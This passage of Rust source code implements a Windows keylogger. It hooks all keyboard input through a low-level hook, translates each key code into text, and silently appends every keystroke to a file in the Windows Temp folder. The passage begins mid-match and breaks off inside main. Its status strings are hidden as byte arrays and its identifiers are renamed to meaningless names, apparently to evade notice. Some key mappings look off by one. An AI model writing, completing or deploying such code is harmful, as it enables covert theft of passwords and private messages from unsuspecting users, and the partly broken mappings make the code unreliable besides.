                        if x1 {
                            "j"
                        } else {
                            "J"
                        }
                    } else if x1 {
                        "J"
                    } else {
                        "j"
                    }
                }
                0x4B => {
                    if caps {
                        if x1 {
                            "k"
                        } else {
                            "K"
                        }
                    } else if x1 {
                        "K"
                    } else {
                        "k"
                    }
                }
                0x4C => {
                    if caps {
                        if x1 {
                            "l"
                        } else {
                            "L"
                        }
                    } else if x1 {
                        "L"
                    } else {
                        "l"
                    }
                }
                0x4D => {
                    if caps {
                        if x1 {
                            "m"
                        } else {
                            "M"
                        }
                    } else if x1 {
                        "M"
                    } else {
                        "m"
                    }
                }
                0x4E => {
                    if caps {
                        if x1 {
                            "n"
                        } else {
                            "N"
                        }
                    } else if x1 {
                        "N"
                    } else {
                        "n"
                    }
                }
                0x4F => {
                    if caps {
                        if x1 {
                            "o"
                        } else {
                            "O"
                        }
                    } else if x1 {
                        "O"
                    } else {
                        "o"
                    }
                }
                0x50 => {
                    if caps {
                        if x1 {
                            "p"
                        } else {
                            "P"
                        }
                    } else if x1 {
                        "P"
                    } else {
                        "p"
                    }
                }
                0x51 => {
                    if caps {
                        if x1 {
                            "q"
                        } else {
                            "Q"
                        }
                    } else if x1 {
                        "Q"
                    } else {
                        "q"
                    }
                }
                0x52 => {
                    if caps {
                        if x1 {
                            "r"
                        } else {
                            "R"
                        }
                    } else if x1 {
                        "R"
                    } else {
                        "r"
                    }
                }
                0x53 => {
                    if caps {
                        if x1 {
                            "s"
                        } else {
                            "S"
                        }
                    } else if x1 {
                        "S"
                    } else {
                        "s"
                    }
                }
                0x54 => {
                    if caps {
                        if x1 {
                            "t"
                        } else {
                            "T"
                        }
                    } else if x1 {
                        "T"
                    } else {
                        "t"
                    }
                }
                0x55 => {
                    if caps {
                        if x1 {
                            "u"
                        } else {
                            "U"
                        }
                    } else if x1 {
                        "U"
                    } else {
                        "u"
                    }
                }
                0x56 => {
                    if caps {
                        if x1 {
                            "v"
                        } else {
                            "V"
                        }
                    } else if x1 {
                        "V"
                    } else {
                        "v"
                    }
                }
                0x57 => {
                    if caps {
                        if x1 {
                            "w"
                        } else {
                            "W"
                        }
                    } else if x1 {
                        "W"
                    } else {
                        "w"
                    }
                }
                0x58 => {
                    if caps {
                        if x1 {
                            "x"
                        } else {
                            "X"
                        }
                    } else if x1 {
                        "X"
                    } else {
                        "x"
                    }
                }
                0x59 => {
                    if caps {
                        if x1 {
                            "y"
                        } else {
                            "Y"
                        }
                    } else if x1 {
                        "Y"
                    } else {
                        "y"
                    }
                }
                0x5A => {
                    if caps {
                        if x1 {
                            "z"
                        } else {
                            "Z"
                        }
                    } else if x1 {
                        "Z"
                    } else {
                        "z"
                    }
                }
                VK_SLEEP => "[SLEEP]",
                VK_NUMPAD0 => "0",
                VK_NUMPAD1 => "1",
                VK_NUMPAD2 => "2",
                VK_NUMPAD3 => "3",
                VK_NUMPAD4 => "4",
                VK_NUMPAD5 => "5",
                VK_NUMPAD6 => "6",
                VK_NUMPAD7 => "7",
                VK_NUMPAD8 => "8",
                VK_NUMPAD9 => "9",
                VK_MULTIPLY => "*",
                VK_ADD => "+",
                VK_SEPARATOR => "-",
                VK_SUBTRACT => "-",
                VK_DECIMAL => ".",
                VK_DIVIDE => "/",
                0x70 => "[F1]",
                0x71 => "[F2]",
                0x72 => "[F3]",
                0x73 => "[F4]",
                0x74 => "[F5]",
                0x75 => "[F6]",
                0x76 => "[F7]",
                0x77 => "[F8]",
                0x78 => "[F9]",
                0x79 => "[F10]",
                0x7A => "[F11]",
                0x7B => "[F12]",
                0x7C => "[F13]",
                0x7D => "[F14]",
                0x7E => "[F15]",
                0x7F => "[F16]",
                0x80 => "[F17]",
                0x81 => "[F18]",
                0x82 => "[F19]",
                0x83 => "[F20]",
                0x84 => "[F21]",
                0x85 => "[F22]",
                0x86 => "[F23]",
                0x87 => "[F24]",
                VK_NUMLOCK => "[NUM-LOCK]",
                VK_SCROLL => "[SCROLL-LOCK]",
                VK_BACK => "[BACK]",
                VK_TAB => "[TAB]",
                VK_CLEAR => "[CLEAR]",
                VK_RETURN => "[ENTER]",
                VK_SHIFT => "[SHIFT]",
                VK_CONTROL => "[CTRL]",
                VK_MENU => "[ALT]",
                VK_PAUSE => "[PAUSE]",
                VK_CAPITAL => "[CAP-LOCK]",
                VK_ESCAPE => "[ESC]",
                VK_SPACE => "[SPACE]",
                VK_PRIOR => "[PAGEUP]",
                VK_NEXT => "[PAGEDOWN]",
                VK_END => "[END]",
                VK_HOME => "[HOME]",
                VK_LEFT => "[LEFT]",
                VK_UP => "[UP]",
                VK_RIGHT => "[RIGHT]",
                VK_DOWN => "[DOWN]",
                VK_SELECT => "[SELECT]",
                VK_PRINT => "[PRINT]",
                VK_SNAPSHOT => "[PRTSCRN]",
                VK_INSERT => "[INS]",
                VK_DELETE => "[DEL]",
                VK_HELP => "[HELP]",
                0x30 => {
                    if x1 {
                        "!"
                    } else {
                        "1"
                    }
                }
                0x31 => {
                    if x1 {
                        "@"
                    } else {
                        "2"
                    }
                }
                0x32 => {
                    if x1 {
                        "#"
                    } else {
                        "3"
                    }
                }
                0x33 => {
                    if x1 {
                        "$"
                    } else {
                        "4"
                    }
                }
                0x34 => {
                    if x1 {
                        "%"
                    } else {
                        "5"
                    }
                }
                0x35 => {
                    if x1 {
                        "^"
                    } else {
                        "6"
                    }
                }
                0x36 => {
                    if x1 {
                        "&"
                    } else {
                        "7"
                    }
                }
                0x37 => {
                    if x1 {
                        "*"
                    } else {
                        "8"
                    }
                }
                0x38 => {
                    if x1 {
                        "("
                    } else {
                        "9"
                    }
                }
                0x39 => {
                    if x1 {
                        ")"
                    } else {
                        "0"
                    }
                }
                VK_LWIN => "[WIN]",
                VK_RWIN => "[WIN]",
                VK_LSHIFT => "[SHIFT]",
                VK_RSHIFT => "[SHIFT]",
                VK_LCONTROL => "[CTRL]",
                VK_RCONTROL => "[CTRL]",
                VK_OEM_1 => {
                    if x1 {
                        ":"
                    } else {
                        ";"
                    }
                }
                VK_OEM_PLUS => {
                    if x1 {
                        "+"
                    } else {
                        "="
                    }
                }
                VK_OEM_COMMA => {
                    if x1 {
                        "<"
                    } else {
                        ","
                    }
                }
                VK_OEM_MINUS => {
                    if x1 {
                        "_"
                    } else {
                        "-"
                    }
                }
                VK_OEM_PERIOD => {
                    if x1 {
                        ">"
                    } else {
                        "."
                    }
                }
                VK_OEM_2 => {
                    if x1 {
                        "?"
                    } else {
                        "/"
                    }
                }
                VK_OEM_3 => {
                    if x1 {
                        "~"
                    } else {
                        "`"
                    }
                }
                VK_OEM_4 => {
                    if x1 {
                        "{"
                    } else {
                        "["
                    }
                }
                VK_OEM_5 => {
                    if x1 {
                        "\\"
                    } else {
                        "|"
                    }
                }
                VK_OEM_6 => {
                    if x1 {
                        "}"
                    } else {
                        "]"
                    }
                }
                VK_OEM_7 => {
                    if x1 {
                        "\""
                    } else {
                        "'"
                    }
                }
                VK_PLAY => "[PLAY]",
                VK_ZOOM => "[ZOOM]",
                VK_OEM_CLEAR => "[CLEAR]",
                VK_CANCEL => "[CTRL-C]",
                _ => "[UNKNOWN]",
            };

            log_to_file(key);
        }

        if w_param == WM_KEYUP as usize
            && (p.vkCode == VK_LSHIFT as u32 || p.vkCode == VK_RSHIFT as u32)
        {
            x1 = false;
        }
    }

    CallNextHookEx(x3, n_code, w_param, l_param)
}

fn log_to_file(content: &str) {
    if let Ok(mut file) = OpenOptions::new()
        .create(true)
        .append(true)
        .open("C:\\Windows\\Temp\\log.txt")
    {
        writeln!(file, "{}", content).unwrap();
    }
}

unsafe fn f2() {
    UnhookWindowsHookEx(x3);
}

fn main() {
    unsafe {
        let s: String = [91, 42, 93, 32, 76, 111, 103, 103, 101, 114, 32, 115, 116, 97, 114, 116, 101, 100]
            .iter()
            .map(|&x| x as char)
            .collect();
        println!("{}", s);

        let h_instance = GetModuleHandleW(null_mut());
        if h_instance.is_null() {
            let s: String = [70, 97, 105, 108, 101, 100, 32, 116, 111, 32, 103, 101, 116, 32, 109, 111, 100, 117, 108, 101, 32, 104, 97, 110, 100, 108, 101]
                .iter()
                .map(|&x| x as char)
                .collect();
            println!("{}", s);
            return;
        }

        x3 = winapi::um::winuser::SetWindowsHookExW(
            winapi::um::winuser::WH_KEYBOARD_LL,
            Some(f1),
            h_instance,
            0,
        );

        if x3.is_null() {
            let s: String = [70, 97, 105, 108, 101, 100, 32, 116, 111, 32, 115, 101, 116, 32, 104, 111, 111, 107]
                .iter()
                .map(|&x| x as char)
                .collect();
            println!("{}", s);
            return;
        }

        let mut msg: winapi::shared::windef::MSG = std::mem::zeroed();
